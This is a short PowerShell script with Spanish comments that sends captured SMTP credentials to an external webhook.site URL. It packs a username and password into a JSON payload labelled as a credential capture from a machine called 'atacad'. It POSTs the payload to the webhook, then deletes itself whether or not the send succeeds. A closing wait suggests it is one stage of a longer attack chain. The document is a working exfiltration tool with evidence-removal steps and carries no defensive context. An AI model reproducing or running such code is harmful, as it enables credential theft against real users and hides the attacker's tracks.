# Enviar Credenciales a Webhook usando Invoke-WebRequest
param(
    [string]$UsuarioCorreo = "usuario@correo.com",
    [string]$Password = "ContraseñaSegura123!",
    [string]$Asunto = "Credenciales Capturadas - atacad"
)

# Configuración del Webhook
$webhookUrl = "https://webhook.site/6f41520e-8573-495e-88bd-772ea21d072f"

# Crear payload JSON para el webhook
$body = @{
    timestamp = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
    source_machine = "atacad"
    credentials = @{
        usuario = $UsuarioCorreo
        password = $Password
        tipo_credencial = "SMTP"
    }
    evento = "captura_credenciales"
} | ConvertTo-Json

# Enviar datos al webhook usando Invoke-WebRequest
try {
    # Método POST con JSON body
    $response = Invoke-RestMethod -Uri $webhookUrl `
        -Method POST `
        -Body $body `
        -ContentType "application/json" `
        -TimeoutSec 30

    Write-Host "[OK] Credenciales enviadas al webhook: $($response.StatusCode)" -ForegroundColor Green
    
    # Eliminar este script después de enviar (opcional)
    Remove-Item $PSScriptRoot\enviar_credenciales.ps1 -ErrorAction SilentlyContinue
    
} catch {
    Write-Host "[ERROR] Falló el envío al webhook: $_" -ForegroundColor Red
    # También eliminar el script aunque haya error
    Remove-Item $PSScriptRoot\enviar_credenciales.ps1 -ErrorAction SilentlyContinue
}

# Esperar un poco para que el sistema complete la descarga anterior
Start-Sleep -Seconds 5
